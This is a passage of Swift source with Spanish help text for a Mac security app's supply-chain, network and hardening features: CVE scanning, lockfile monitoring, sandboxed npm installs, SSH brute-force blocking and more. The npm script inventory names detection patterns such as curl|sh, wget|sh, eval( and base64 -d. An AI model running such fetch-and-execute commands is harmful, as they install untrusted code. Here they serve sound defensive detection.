                • Análisis de carpeta: `.git`, `node_modules`, `target`, `vendor`, `dist`, `build`, `__pycache__` y `venv` se omiten automáticamente, igual que los archivos de más de 2 MB y los binarios.
                • Aviso de permiso: elegir una carpeta protegida como Escritorio o Descargas muestra primero un aviso único que explica por qué se necesita el acceso y que el análisis es Zero Telemetry, antes de la solicitud de macOS.
                • `audit_secrets` tiene, para una ruta de directorio, el argumento booleano opcional `include_build_output`. El análisis recursivo de la carpeta no lee dist ni build, para no informar dos veces del código generado; por eso los archivos que publica un sitio web quedaban sin comprobar. Con `include_build_output` en true también lee las carpetas dist, build, out, .next/static, .output/public, .svelte-kit/output, public y static del proyecto (o la propia carpeta si no existe ninguna) y busca claves de API, claves privadas y claves de criptoactivos incrustadas, JWT y source maps (archivos .map) que no deben estar en producción, y añade `buildOutput` al resultado. Un valor encontrado solo se muestra con sus 4 primeros caracteres y su longitud. Los límites son 5 MB por archivo, 200 MB en total y 20 000 archivos. Un enlace simbólico solo se sigue si permanece dentro de la carpeta.
                • Se ejecuta en un hilo en segundo plano sin congelar la interfaz. No se envía nada a ningún sitio.
                """,
                recommendation: "Úsala antes de publicar un repositorio o de pegar código en un chat de IA."
            ),
            LocalizedEntry(
                id: "feat_package_cve_scan",
                title: "Comprobación de CVE de paquetes (Homebrew + 7 ecosistemas, incl. npm / PyPI / crates.io, Zero Telemetry)",
                summary: "Compara los paquetes de Homebrew instalados y los archivos de bloqueo de dependencias en las carpetas de proyecto que elijas con mapas de CVE conocidas guardados en el dispositivo. El propio análisis no realiza ninguna solicitud de red. Disponible en la edición gratuita.",
                details: """
                • Abrir: Protección contra malware → «📦 Comprobación de CVE de paquetes (Homebrew)…». Para dependencias, añade carpetas de proyecto en la pestaña Dependencias.
                • Homebrew: `brew list --versions` se compara con una tabla de fórmula a CPE generada a partir de datos reales de NVD. Los hallazgos llevan un nivel de confianza: confirmed (tabla verificada) o gray (coincidencia de palabra clave no verificada que podría ser un falso positivo).
                • Dependencias: analiza package-lock.json / requirements.txt / Pipfile.lock / poetry.lock / Cargo.lock / Gemfile.lock / composer.lock / go.sum / pom.xml y los compara con mapas de CVE conocidas para npm, PyPI, crates.io, RubyGems, Packagist, Go y Maven (de OSV.dev, CVSS 7,0 o superior).
                • Entrega de datos: los mapas de CVE se obtienen aproximadamente una vez por semana desde un manifiesto firmado, solo en recepción. Antes de obtenerse se muestran como aún no descargados y no detectan nada.
                • Herramientas MCP: `run_package_cve_scan` (Homebrew) y `run_package_cve_scan_languages` (dependencias, argumento `watchedFolders`).
                • Cuando no se comprobó nada: sin Homebrew, con un brew que falla o sin paquetes, la ventana muestra un «no se comprobó nada» gris en lugar del «no se encontró nada» verde (homebrewInventory de `run_package_cve_scan` es brew_missing o brew_failed). Si falla la actualización de los datos CVE, la ventana y el menú muestran cuándo se actualizó por última vez y por qué falló, y también aparece en feedUpdates de `get_guard_status`.
                • Cuando las actualizaciones se detienen: si el actualizador no ha comprobado un conjunto de datos en uso durante una semana (dos semanas para los dos mapas de CVE, que se descargan una vez por semana; una comprobación fallida cuenta como comprobación), el menú muestra una línea de aviso con el nombre de los datos y cuándo se comprobaron por última vez. En `get_guard_status`, la protección signedUpdates figura como off con el motivo state_stale, y esos datos tienen stale: true en feedUpdates. Son el mapa de CVE de paquetes y las reglas web, la lista de enlaces mientras las actualizaciones automáticas de la protección de enlaces estén activadas (Pro) y el mapa de CVE del análisis activo mientras el análisis activo esté activado. Al reiniciar RoamSwitch se comprueba de inmediato. Unos datos que nunca se han comprobado no cuentan como detenidos; las ventanas muestran «Aún no se ha actualizado».
                • Comprobación automática (Pro, activada por defecto): sin abrir la ventana ni usar MCP, cuando la escritura de un lockfile de una carpeta de proyecto registrada se calma, justo después de arrancar y una vez al día, comprueba si las dependencias tienen una vulnerabilidad cuya explotación ha confirmado la CISA (KEV) o cuyo EPSS es de 0,9 o más y que no cubre ninguna aceptación vigente, y le avisa (los mapas CVE y la lista KEV cambian a diario, así que un lockfile sin cambios puede pasar a estar afectado). No se envía nada. Una notificación por comprobación; lo ya comunicado no se repite (se comunica de nuevo si se corrige y vuelve). Un ecosistema sin mapa CVE se considera no comprobado y no dice nada, y mientras no haya carpetas registradas no hace nada (motivo no_folders_registered). Desactívela con «Comprobar automáticamente las vulnerabilidades de dependencias (Pro)» en el menú; su estado es dependencyWatch en `get_guard_status`. La edición Linux tiene la misma función (la hace el demonio, sin distinción Pro).
                • Node.js en sí: también se revisa el Node.js que no pertenece ni a Homebrew ni a MacPorts (instalador oficial, nvm, fnm, Volta, asdf, mise o n, un tarball en /opt y similares). La versión se lee sin ejecutar el binario, se añade a la lista de Homebrew como `node <versión>` y se compara con las filas node del mismo mapa. En un Mac sin Homebrew, lo encontrado cuenta igualmente como revisado.
                • PHP en sí: también se revisa el PHP que no pertenece ni a Homebrew ni a MacPorts (MAMP, XAMPP, un tarball o una compilación desde el código fuente en /usr/local o /opt, phpbrew, asdf, phpenv o mise). La versión se lee sin ejecutar el binario, se añade a la lista de Homebrew como `php <versión>` y se compara con las filas php del mismo mapa.
                • Nivel: cada hallazgo del resultado MCP lleva tier (kev = en la lista KEV de la CISA, epss_high = EPSS de 0,9 o más, info = el resto). `format: "sarif"` devuelve SARIF 2.1.0.
                """,
                recommendation: "Ejecuta el análisis de Homebrew regularmente, registra los proyectos activos en la pestaña Dependencias, y actualiza cuanto antes los paquetes con CVE graves."
            ),
            LocalizedEntry(
                id: "feat_lockfile_tamper_guard",
                title: "Monitorización de manipulación de lockfiles de dependencias (Lockfile FIM, Pro)",
                summary: "Vigila continuamente package-lock.json / yarn.lock / pnpm-lock.yaml / npm-shrinkwrap.json mediante una línea base SHA-256, detectando manipulación externa vía CI o la cadena de suministro. Solo Pro.",
                details: """
                • Cómo abrir: alterne desde el elemento de la barra de menús «🔔/✅ Supervisar periódicamente la manipulación de lockfiles de dependencias (Pro)».
                • Archivos vigilados: las mismas carpetas de proyecto registradas en la pestaña «Dependencias» de «Comprobación de CVE de paquetes» — sin lista de carpetas separada.
                • Detección: diferencia de línea base SHA-256 mediante CryptoKit, con detección casi en tiempo real vía FSEvents más un análisis de respaldo cada hora.
                • Urgencia de la notificación: si npm/yarn/pnpm se está ejecutando en el momento de la detección, se registra en el historial de notificaciones con una alerta silenciosa; en caso contrario es una alerta crítica normal. La detección en sí nunca se omite en ningún caso.
                • Se desactiva automáticamente si se pierde la licencia Pro.
                • Aceptar cambios: la referencia nunca avanza sola. Para un cambio hecho por usted (p. ej. npm install), elija «Actualizar la referencia de lockfiles al estado actual…» en la barra de menús para que el estado actual pase a ser la referencia. Los cambios ya notificados se guardan, por lo que la misma notificación no se repite al reiniciar la app.
                • Sin ninguna carpeta registrada, no se vigila nada. El elemento del menú muestra «Sin carpetas que vigilar» y la protección está off en `get_guard_status` (motivo no_folders_registered). Registre sus carpetas de proyecto en «Comprobación de CVE de paquetes».
                """,
                recommendation: "Registre los proyectos importantes en la pestaña «Dependencias» de «Comprobación de CVE de paquetes» y déjelo activado (predeterminado con Pro activo)."
            ),
            LocalizedEntry(
                id: "feat_package_lifecycle_script_scan",
                title: "Inventario de scripts de instalación (scripts de ciclo de vida de package.json de npm, Pro)",
                summary: "Enumera los scripts preinstall/install/postinstall/prepare declarados por los archivos package.json bajo node_modules. Muestra código que se ejecuta incondicionalmente al hacer npm install — no es un veredicto de amenaza. Solo Pro.",
                details: """
                • Cómo abrir: menú «Protección contra malware» → «📦 Comprobación de CVE de paquetes (Homebrew)…» → pestaña «Scripts de instalación (npm) (Pro)». Analiza las mismas carpetas de proyecto que la pestaña «Dependencias».
                • Alcance: un nivel bajo node_modules (más un nivel adicional para paquetes @scope/). Nunca desciende al node_modules propio de un paquete.
                • Marcado de referencia únicamente: los comandos que coinciden con curl|sh, wget|sh, eval(, base64 -d o node -e reciben una insignia ⚠️ — una heurística ligera, no un veredicto; muchos scripts legítimos (compilaciones de módulos nativos, etc.) también coinciden.
                • Sin ninguna conexión de red, y nunca se ejecuta nada — un inventario puramente estático.
                • Diferencia con el estado revisado: al pulsar «Marcar el estado actual como revisado» se registra el estado actual de los paquetes (los comandos de los scripts solo como hashes, y si un paquete incluye código compilado). Desde la siguiente lista se muestran los paquetes que desde entonces han ganado código que se ejecuta al instalar: un script añadido, un script cuyo comando ha cambiado, código compilado añadido (`binding.gyp`, `.node`, `.so`, `.dylib`, `.dll` o un ejecutable) y un paquete nuevo que trae alguna de esas cosas. Los scripts y paquetes que ya no están no se muestran. Solo una persona puede marcar el estado como revisado; ni la lista ni la herramienta MCP lo hacen (el resultado MCP incluye `drift` y `baselineAcceptedAt`). El registro está en `~/Library/Application Support/RoamSwitch/package_install_baseline.json` (modo 0600).
                • Herramienta MCP: `run_package_lifecycle_script_scan` (argumento `watchedFolders`, solo Pro).
                • Comprobación automática (Pro, activada por defecto): sin usar la ventana ni MCP, la app comprueba por sí misma las carpetas de proyecto registradas cuando package.json, un lockfile o node_modules/.package-lock.json cambia y se calma, poco después del inicio y una vez al día. Busca un aumento del código que se ejecuta al instalar y nombres de dependencias parecidos a paquetes conocidos, y le avisa (sin red, sin ejecutar nada). Una carpeta sin estado confirmado no se compara; se le avisa una sola vez de que la revise y la registre. Solo una persona puede marcar un estado como confirmado; la comprobación automática nunca modifica ese registro. Un elemento del menú la desactiva.
                """,
                recommendation: "Para cualquier script marcado con ⚠️, compruebe si el paquete realmente lo necesita — preste especial atención a los scripts postinstall de paquetes poco conocidos."
            ),
            LocalizedEntry(
                id: "feat_npm_audit_signatures",
                title: "Verificación de firmas/procedencia de npm (npm audit signatures, opcional, Pro)",
                summary: "Contacta con el registro de npm para verificar las firmas/procedencia de los paquetes instalados. La única función de RoamSwitch que se comunica con npmjs.com — desactivada de forma predeterminada, requiere activación explícita y confirmación en cada ejecución. Solo Pro.",
                details: """
                • Cómo activarla: el interruptor «Activar la verificación de firmas de npm» en la pestaña «📦 Comprobación de CVE de paquetes» → «Verificación de firmas de npm (opcional) (Pro)». Esto solo desbloquea el botón «Ejecutar auditoría» de cada carpeta de proyecto — nunca envía nada por sí solo. Cada ejecución se confirma con «¿Contactar con el registro de npm?».
                • Qué hace: ejecuta `npm audit signatures` con la carpeta indicada como directorio de trabajo, contactando con el registro de npm (registry.npmjs.org). Es la única función de RoamSwitch que se comunica con npmjs.com.
                • Salida: se muestra la salida del propio comando npm tal cual (nunca interpretada manualmente). Un código de salida distinto de cero, o términos como «invalid»/«missing registry signature» en la salida, reciben una marca de atención ligera.
                • Si no se encuentra el comando npm, aparece un mensaje que sugiere instalar Node.js/npm.
                • Herramienta MCP: `run_npm_audit_signatures` (argumento `directory`, doble control: Pro más el interruptor de activación). `directory` solo se acepta dentro de una carpeta de proyecto registrada en RoamSwitch. npm se ejecuta con el registro fijado en registry.npmjs.org, ignorando la configuración de npm del usuario/proyecto, con un tiempo límite de 90 segundos.
                """,
                recommendation: "Actívela solo para una auditoría de dependencias antes de desplegar o al investigar una posible vulneración de la cadena de suministro — no es necesario dejarla activada siempre."
            ),
            LocalizedEntry(
                id: "feat_npm_sandboxed_install",
                title: "Instalación npm/pnpm en sandbox (roamswitch-npm, Pro)",
                summary: "Un wrapper de intervención real, no solo detección, que confina únicamente la ejecución de los scripts preinstall/install/postinstall/prepare dentro de un sandbox sin acceso a la red (sandbox-exec), ejecutando realmente la instalación en su nombre. Solo Pro.",
                details: """
                • Cómo activarlo: el botón «Instalar» en «📦 Comprobación de CVE de paquetes» → «Instalación en sandbox (npm/pnpm) (Pro)» coloca el wrapper de línea de comandos `roamswitch-npm` en ~/Library/Application Support/RoamSwitch/bin/.
                • Flujo de dos fases: ① La fase de descarga ejecuta `npm install --ignore-scripts` / `pnpm install --ignore-scripts` con normalidad, con acceso a la red. ② La fase de scripts ejecuta `npm rebuild` / `pnpm rebuild` (además de `run prepare` si la raíz lo declara) bajo un perfil de sandbox-exec con `(deny network-outbound)`.
                • Mecanismo de sandbox: la versión de Linux usa bwrap para restringir el sistema de archivos; como macOS no tiene una tecnología equivalente, en su lugar se usa el bloqueo de red, verificado en hardware real (`(allow default)` + `(deny network-outbound)`). No se restringen las lecturas/escrituras de archivos ni el lanzamiento de procesos hijos.
                • Alias de shell: se pueden añadir dos líneas de alias que enrutan `npm`/`pnpm` a través del wrapper al archivo de configuración de su shell (opcional, solo se añaden — el contenido existente no se modifica).
                • Vista previa: antes de ejecutar, puede listar los scripts de ciclo de vida de la carpeta del proyecto (el mismo escáner que usa «Inventario de scripts de instalación»).
                • Si sandbox-exec no está disponible o falla, nunca se recurre silenciosamente a una ejecución sin sandbox. yarn no es compatible. No hay herramienta GTK/MCP: es una herramienta de línea de comandos que se usa desde una terminal.
                """,
                recommendation: "Para proyectos con paquetes desconocidos, o proyectos obtenidos de fuentes externas, use `roamswitch-npm install` en lugar de un npm/pnpm install habitual."
            ),
            LocalizedEntry(
                id: "feat_typosquat_guard",
                title: "Detección de typosquatting (npm/pnpm package.json, Pro)",
                summary: "Compara los nombres de dependencias de package.json con una lista de paquetes npm populares mediante distancia de edición (Levenshtein 1-2), señalando un posible typosquatting como expres→express o loadash→lodash. La propia aplicación no establece ninguna conexión de red para ello. Solo Pro.",
                details: """
                • Alcance: solo las dependencies/devDependencies/optionalDependencies propias del proyecto en package.json (peerDependencies queda fuera de alcance). node_modules (dependencias transitivas ya instaladas) también queda deliberadamente fuera de alcance — un error tipográfico se introduce en el momento en que una persona añade una dependencia a package.json.
                • Lógica de comparación: una implementación estándar de programación dinámica de la distancia de Levenshtein compara cada nombre de dependencia con una lista de paquetes npm populares. Los paquetes con ámbito (`@scope/pkg`) se comparan por su nombre base (`pkg`). Los candidatos cuya longitud difiere en más de 2 se omiten mediante un filtro previo económico. El umbral es una distancia de edición de hasta 2 para nombres populares de 8 o más caracteres, y solo distancia 1 para nombres más cortos.
                • Comparación sin la terminación js: un nombre de dependencia que termina en `js` o `.js` (nodemonjs, zustand.js) también se compara, sin esa terminación, con cada nombre popular sin la suya (la terminación hace que la distancia simple supere el umbral). Solo el nombre comprobado debe llevar la terminación: un `chart` o `core` real no se considera imitación de `chart.js` o `core-js`. Los nombres que terminan en `-js` o `_js` (postcss-js) quedan fuera de esta segunda comparación.
                • Cómo se mantiene actualizada la lista: la lista de nombres de paquetes populares con la que se compara la distribuye `PackageCveMapUpdater` mediante el mismo manifiesto (obtenido aproximadamente una vez por semana), de solo recepción y firmado con Ed25519 que los mapas de CVE (una semilla incorporada en tiempo de compilación más una sustitución de dos niveles, prefiriendo la que tenga el `mapVersion` más reciente). La lista puede actualizarse sin esperar a una versión de la aplicación.
                • Información de referencia, no un veredicto — una lista blanca conocida suprime algunos paquetes legítimos similares (por ejemplo, preact), pero no es exhaustiva.
                • Cómo abrirlo: pestaña «📦 Comprobación de CVE de paquetes» → «Detección de typosquatting (Pro)», dirigida a las mismas carpetas de proyecto que la pestaña «Dependencias». MCP: `run_typosquat_scan` (argumento `watchedFolders`, solo Pro).
                • Comprobación automática (Pro, activada por defecto): sin usar la ventana ni MCP, la app comprueba por sí misma las carpetas de proyecto registradas cuando package.json, un lockfile o node_modules/.package-lock.json cambia y se calma, poco después del inicio y una vez al día. Busca un aumento del código que se ejecuta al instalar y nombres de dependencias parecidos a paquetes conocidos, y le avisa (sin red, sin ejecutar nada). Una carpeta sin estado confirmado no se compara; se le avisa una sola vez de que la revise y la registre. Solo una persona puede marcar un estado como confirmado; la comprobación automática nunca modifica ese registro. Un elemento del menú la desactiva.
                """,
                recommendation: "Vuelva a comprobar cualquier dependencia marcada con ⚠️ para ver si se trata realmente de un error tipográfico — preste especial atención a los nombres de paquetes desconocidos."
            ),
            LocalizedEntry(
                id: "feat_dependency_source_scan",
                title: "Revisión de orígenes de dependencias (pip / npm, Pro)",
                summary: "Lee los archivos del proyecto y busca ajustes que permiten la confusión de dependencias (un paquete público ocupa el lugar de uno privado con el mismo nombre): extra-index-url de pip y ámbitos de npm que vienen de un registro privado que ningún .npmrc fija.",
                details: """
                • Qué informa: ① `pip_extra_index_url`: una línea `--extra-index-url` / `extra-index-url` en requirements*.txt, pip.conf, pyproject.toml o uv.toml. pip consulta ese origen y PyPI y toma la versión más alta, así que gana un paquete público del mismo nombre con una versión mayor. ② `npm_scope_not_pinned`: un archivo de bloqueo de npm (package-lock.json, npm-shrinkwrap.json, yarn.lock v1, pnpm-lock.yaml) resuelve paquetes de un @ámbito desde un registro distinto de npmjs.org, y ningún .npmrc del proyecto, de las carpetas superiores hasta la carpeta registrada ni de la carpeta personal asigna ese ámbito con `@ámbito:registry=`.
                • Qué no hace: no pregunta a ningún registro si un nombre está libre, no envía solicitudes de red y no ejecuta nada. Un resultado es un aviso sobre un ajuste, no la prueba de un ataque; también se lista un origen privado que sea el único donde existen esos nombres. Las credenciales dentro de una URL se descartan; solo se muestra el host.
                • No cubierto: paquetes npm sin ámbito de un registro privado (ninguna clave de .npmrc puede fijarlos), archivos de bloqueo de yarn Berry (no registran el origen), orígenes de Poetry, uv `[[tool.uv.index]]` y URL de índice que no sean http(s).
                • Cómo abrirlo: pestaña «📦 Comprobación de CVE de paquetes» → «Orígenes de dependencias (Pro)», dirigida a las mismas carpetas de proyecto que la pestaña «Dependencias». MCP: `run_dependency_source_scan` (argumento `watchedFolders`, solo Pro).
                """,
                recommendation: "En pip, es mejor un único `--index-url` hacia un índice privado que refleje PyPI que usar `--extra-index-url`. En npm, añada `@ámbito:registry=<su registro>` al .npmrc del proyecto para cada ámbito privado."
            ),
            LocalizedEntry(
                id: "feat_port_scan_guard",
                title: "Detección de escaneo de puertos entrante (bloqueo automático, Pro)",
                summary: "Detecta y notifica sobre una IP de origen que se ha conectado a numerosos puertos distintos (15 o más) en poco tiempo (5 minutos), la firma clásica de herramientas de reconocimiento como nmap/masscan. Un origen de escaneo detectado se bloquea automáticamente durante 10 minutos de forma predeterminada. Solo Pro.",
                details: """
                • Cómo funciona: el helper privilegiado supervisa los registros de pf (filtro de paquetes) mediante `tcpdump -i pflog0` y marca una IP de origen que alcanza suficientes puertos de destino distintos en una ventana corta. La detección se basa únicamente en los registros; nunca modifica ni inspecciona el contenido del tráfico. Corresponde a `port_scan_detect.rs` de la edición Linux (nftables `log` + `journalctl`).
                • Bloqueo automático: un origen de escaneo detectado se añade a una regla de pf y se bloquea durante 10 minutos de forma predeterminada mediante `PFRulesetCoordinator`. El bloqueo automático puede activarse o desactivarse de forma independiente a la propia función de detección.
                • Notificaciones: se envía una notificación de macOS en cada detección (y bloqueo), y también se registra en la línea temporal de incidentes unificada.
                • Cómo abrirlo: barra de menús → “Monitor de puertos y dispositivos” → “🔍 Detección de escaneo de puertos entrante (Pro)”. Tanto activarlo como desactivarlo pasa por un cuadro de confirmación. Se activa automáticamente al activar Pro (se conserva la decisión de desactivarlo). Mientras el asistente con privilegios no esté aprobado, no ocurre nada; arranca solo cuando se aprueba. Solo el bloqueo automático se puede desactivar por separado, con “Bloquear automáticamente los orígenes de escaneo de puertos entrante (10 min)” en el mismo menú.
                """,
                recommendation: "No existe una lista blanca por IP, y un bloqueo se levanta automáticamente a los 10 minutos. Si ejecuta regularmente una herramienta de escaneo legítima en casa o en el trabajo (inventario de activos, escaneo de vulnerabilidades, etc.), considere desactivar el bloqueo automático (dejando solo la detección/notificación) mientras se ejecuta, para evitar bloqueos repetidos por falsos positivos."
            ),
            LocalizedEntry(
                id: "feat_ssh_guard",
                title: "Detección y bloqueo de fuerza bruta SSH (Pro)",
                summary: "Solo mientras el inicio de sesión remoto (SSH) está activado, lee el registro de sshd, detecta los orígenes que fallan muchas veces al iniciar sesión en poco tiempo y te avisa. De forma predeterminada bloquea las conexiones SSH nuevas de ese origen durante una hora (4 veces más cada vez que se repite, hasta 7 días). Solo Pro.",
                details: """
                • Cómo funciona: el asistente con privilegios lee las líneas de sshd con `log stream` (el registro unificado). En un Mac con el inicio de sesión remoto desactivado no se lee nada (una vez por minuto solo comprueba si el servicio está cargado). Como el nombre de usuario de una línea lo elige el atacante, el asistente no interpreta las líneas por sí mismo: lo hace un proceso aparte con privilegios reducidos. La dirección de origen se lee del final de la línea (la parte que escribe el propio sshd), de modo que una dirección falsa metida en un nombre de usuario no puede hacer que se bloquee a un tercero. Las líneas escritas por algo que no sea sshd (por ejemplo `logger -t sshd`) se ignoran.
                • Fallos contados: `Failed password`, `Invalid user`, desconexión antes de autenticar y `maximum authentication attempts exceeded`. Un intento aparece en varias líneas y no se cuenta dos veces; `Failed publickey` no cuenta. Por defecto: 6 en 10 minutos. IPv6 se cuenta por /64.
                • Bloqueo: una regla de pf descarta solo las conexiones nuevas (SYN) a los puertos SSH (22 y cualquier Port de sshd_config). Las sesiones ya establecidas no se cortan. La puerta de enlace, el DNS y la dirección de este propio Mac nunca se bloquean. Se gestiona aparte del bloqueo por escaneo de puertos, del kill switch de VPN y del bloqueo de puertos, de modo que ninguno rompe a otro. Nunca inicia un aislamiento de red (Air-Gap). Los bloqueos caducados se levantan en una limpieza cada minuto, así que un bloqueo puede durar hasta un minuto más.
                • Exclusiones: los orígenes de tu lista de exclusión (IP/CIDR), los que tienen una conexión SSH abierta en este momento y los que iniciaron sesión con clave pública en los últimos 30 días nunca se bloquean. En un Mac donde se ejecute fail2ban, sshguard o DenyHosts, el bloqueo se les deja a ellos y solo se te avisa.
                • Notificaciones: solo cuando se bloquea un origen y cuando un inicio de sesión tiene éxito desde un origen que venía fallando (crítico; la sesión no se corta), agrupadas por origen. Un único fallo nunca notifica. Los inicios de sesión (Accepted) se registran con origen, cuenta, método de autenticación y huella de la clave (los últimos 200) y también alimentan la pista de las notificaciones de alteración de archivos del sistema. ATT&CK: T1110.
                • Cómo abrirlo: barra de menús → «Monitor de puertos y dispositivos» → «🔑 Detección y bloqueo de fuerza bruta SSH (Pro)». Los límites, la lista de exclusión y la lista de orígenes bloqueados (con opción de liberar) están en «Ajustes del bloqueo de fuerza bruta SSH…». Se activa automáticamente al activar Pro (se respeta la decisión de desactivarlo). MCP: `get_ssh_guard_incidents` (solo lectura).
                • Limitar los orígenes SSH (Pro, desactivado por defecto): en «Ajustes del bloqueo de fuerza bruta SSH…», «Limitar los orígenes SSH» recibe las direcciones IP o rangos permitidos (IPv4 e IPv6, admite CIDR, hasta 64 líneas). Activado, pf rechaza las nuevas conexiones (SYN) a los puertos SSH desde cualquier origen que no esté en la lista. Las sesiones ya abiertas no se cortan. Este Mac y el bucle local están permitidos sin figurar en la lista. El asistente con privilegios rechaza activarlo si la lista está vacía o si un inicio de sesión abierto ahora no está en ella (no se da por buena la comprobación de la app). Si la regla no se carga en pf, no se muestra como activada. Las conexiones a través de una VPN (como Tailscale) se juzgan por su dirección de origen: añade el rango necesario (100.64.0.0/10 para Tailscale). El estado vuelve tras reiniciar el asistente y el Mac, y un Port añadido a sshd_config se recoge en menos de un minuto. No se añade ninguna regla pass, así que no atraviesa un kill-switch de VPN. Es una regla distinta de los bloqueos por fuerza bruta y no se afectan entre sí. Si termina Pro, no se quita automáticamente; siempre puedes quitarla tú con «Quitar el límite».
                """,
                recommendation: "Si tu propia dirección cambia al viajar, inicia sesión antes una vez con clave pública o añade el rango a la lista de exclusión para que no te bloqueen por error. Si te bloquean, libera el origen desde la lista de la ventana de ajustes. Dejar de usar autenticación por contraseña y usar solo clave pública hace inútil la fuerza bruta."
            ),
            LocalizedEntry(
                id: "feat_sensor_pairing",
                title: "Emparejar RoamSwitch Sensor (código de emparejamiento, Pro)",
                summary: "Gestiona el emparejamiento de confianza mutua con un producto independiente, “RoamSwitch Sensor” (un concentrador de auditoría activa dedicado), en la misma LAN. Usa un flujo de emparejamiento activo mediante un código que emite el Sensor — sin descubrimiento automático por mDNS, ya que se asume que el Sensor funciona con una IP fija. Solo Pro.",
                details: """
                • Cómo funciona: genera y conserva de forma persistente el propio par de claves Ed25519 de este dispositivo. Para emparejar, este dispositivo se conecta al listener TCP del Sensor (puerto 50543) con un código de emparejamiento de un solo uso emitido por el operador del Sensor (caduca 10 minutos después de emitirse), junto con la dirección/nombre de host de este dispositivo. Si el código es válido, el Sensor añade la clave pública de este dispositivo a su lista de confianza.
                • Solicitar una auditoría: una vez emparejado, “Solicitar auditoría al Sensor” pide al Sensor que ejecute una auditoría activa (verificación de accesibilidad). Como el Sensor genera los resultados de forma asíncrona, el propio proceso auxiliar privilegiado (siempre activo) de este dispositivo consulta el resultado cada 5 minutos, hasta 5 veces. Los resultados obtenidos también se guardan en este dispositivo y se muestran en “Resultados de auditoría” en la pantalla de ajustes.
                • Cómo abrirlo: barra de menús → “Monitor de puertos y dispositivos” → “🔍 Emparejar RoamSwitch Sensor…”. Muestra la clave pública/dirección de este propio dispositivo (con botón de copiar), los Sensors emparejados (con botón de desemparejar), un formulario para introducir el código de emparejamiento y la lista de resultados de auditoría.
                • Usa el mismo protocolo de control TCP que la edición para Linux (`roamswitch-core::sensor_pairing`) — puerto 50543, JSON delimitado por saltos de línea, firmas Ed25519.
                • Protección del transporte (TLS): la API de control se usa sobre TLS 1.3 y el certificado del Sensor solo se considera fiable fijando su huella digital (SHA-256 del certificado; no se validan la CA ni el nombre de host). Al emparejar, usted introduce a mano la huella digital que muestra la pantalla del propio Sensor (nunca se obtiene por la red). La solicitud de emparejamiento queda vinculada mediante firma a esa huella y a la clave de este dispositivo, por lo que un intermediario con otro certificado fracasa. Si el Sensor regenera su certificado (tls rotate), se rechazan las conexiones; vuelva a fijarlo con «Registrar / actualizar huella digital» usando el nuevo valor de la pantalla del Sensor (nunca automático). Un Sensor emparejado antes de existir la fijación sigue usando texto sin cifrar (con una advertencia en la ventana); si TLS falla, no hay retroceso automático a texto sin cifrar.
                """,
                recommendation: "Use únicamente un código de emparejamiento emitido realmente desde la pantalla de operador de un Sensor que usted mismo configuró. Si le piden introducir un código desconocido, no empareje — consulte con quien administre la red."
            ),
            LocalizedEntry(
                id: "feat_security_health_checker",
                title: "Auditoría de seguridad Mac (puntuación y pasos de corrección)",
                summary: "Comprueba el Mac en áreas como el endurecimiento del sistema, la defensa de red, la autenticación y el control de acceso, la exposición de puertos, la protección contra malware y la defensa física de dispositivos, y muestra una puntuación de 0 a 100, una nota, y los pasos para corregir cada punto no superado. Disponible en la edición gratuita.",
                details: """
                • Endurecimiento del sistema: 1. FileVault, 2. SIP (Protección de la integridad del sistema), 3. Gatekeeper, 4. actualizaciones de seguridad automáticas, 5. Apple XProtect, 6. copia de seguridad (la última copia de Time Machine tiene como máximo 7 días; no se prueba la restauración).
                • Defensa de red: 7. cortafuegos de macOS, 8. modo sigiloso, 9. fuerza del cifrado Wi-Fi, 10. monitor de suplantación ARP, 11. fijación ARP de la puerta de enlace, 12. detección automática de proxy (WPAD / PAC).
                • Autenticación y control de acceso: 13. configuración de inicio de sesión SSH remoto (inicio de sesión root desactivado, solo autenticación por clave), 14. escalada de privilegios sudo (auditoría `NOPASSWD`), 15. archivos de credenciales de agentes de IA.
                • Servicios y exposición de puertos: 16. puertos expuestos.
                • Protección contra malware y descargas: 17. Protección web y correo, 18. Protección contra amenazas DNS, 19. protección contra phishing y enlaces maliciosos (aviso de sitio fraudulento de Safari).
                • Puertos físicos y dispositivos: 20. Protección física del puerto contra USB no autorizado / BadUSB, 21. protección de conexión de accesorios de macOS.
                • No aplicable: el cortafuegos y el modo sigiloso en una red de confianza, el SSH cuando el inicio de sesión remoto está desactivado, y la auditoría sudo antes de conectar el asistente se excluyen de la puntuación.
                • 22. Certificados de confianza añadidos (autoridades de certificación) (`trust_anchors`, defensa de red): lee `security dump-trust-settings` para el dominio de usuario y el dominio de administrador. Un certificado solo tiene ajustes de confianza ahí cuando los ha establecido una persona, un administrador o un perfil, así que los certificados listados son los que alguien ha añadido. Las raíces propias de Apple no se cuentan, ni tampoco un certificado cuyo resultado de confianza es «deny» (desconfianza). Si el nombre de un certificado añadido parece una herramienta de interceptación (mitm, proxy, charles, fiddler, burp, portswigger, zscaler, netskope, squid, inspection, sslsplit), la comprobación falla y lo nombra (como máximo 3 nombres). Cualquier otro certificado añadido (una raíz de empresa, mkcert) se muestra como información y la comprobación se supera (no pasa nada si lo configuró usted). Si no se puede leer el comando, la comprobación queda como «no se pudo verificar». Por qué: un proxy que lee el tráfico cifrado, contraseñas y claves de API incluidas, necesita que el Mac confíe en su autoridad de certificación. Lo que no ve: un certificado que una aplicación lleva consigo y cuándo se añadió un certificado; uno nuevo no se notifica al aparecer. Cobertura de detección: T1553.004 (parcial). No cambia nada y no envía nada.
                • 23. Vulnerabilidades con alta probabilidad de explotación (software instalado) (`package_cve_exposure`, endurecimiento del sistema): comprueba los paquetes de Homebrew y PHP. Los paquetes de Homebrew leídos con `brew list --versions` se comparan con los datos firmados de CVE conocidos (para Homebrew) que entrega el actualizador y con la lista KEV de la CISA que llega cada día. No se supera si queda en una versión afectada una vulnerabilidad que la CISA ha confirmado como explotada (KEV) o con un EPSS del 90 % o más, y se indican el nombre del paquete y el número de CVE (hasta 3 en la línea de estado). Los hallazgos cubiertos por una aceptación de riesgo no caducada no cuentan. En PHP lee la versión de los ejecutables de Homebrew, MAMP, Herd y PATH, y los ajustes de php.ini, FPM y Apache. PHP no supera la comprobación con una versión anterior a la corrección (las dos vulnerabilidades críticas CVE-2026-109618 y CVE-2026-109619; corregidas en 8.2.35, 8.3.36, 8.4.27 y 8.5.12; 8.1 y anteriores no tienen corrección) o con las condiciones de CVE-2026-115560 (un ajuste php_binary o php_serialize, código de la aplicación que lo cambia con ini_set() y upload_progress activado, todo a la vez; aún sin corrección). Los avisos de gravedad media o inferior, como mod_php o upload_progress activado, no lo hacen fallar. Un php de Homebrew que figura en los datos se cuenta según los datos, no dos veces. Los ejecutables de PHP solo se inician para mostrar su versión. Sin conexión de red. El resultado se conserva 30 minutos; si no termina en 20 segundos, el elemento indica «No se 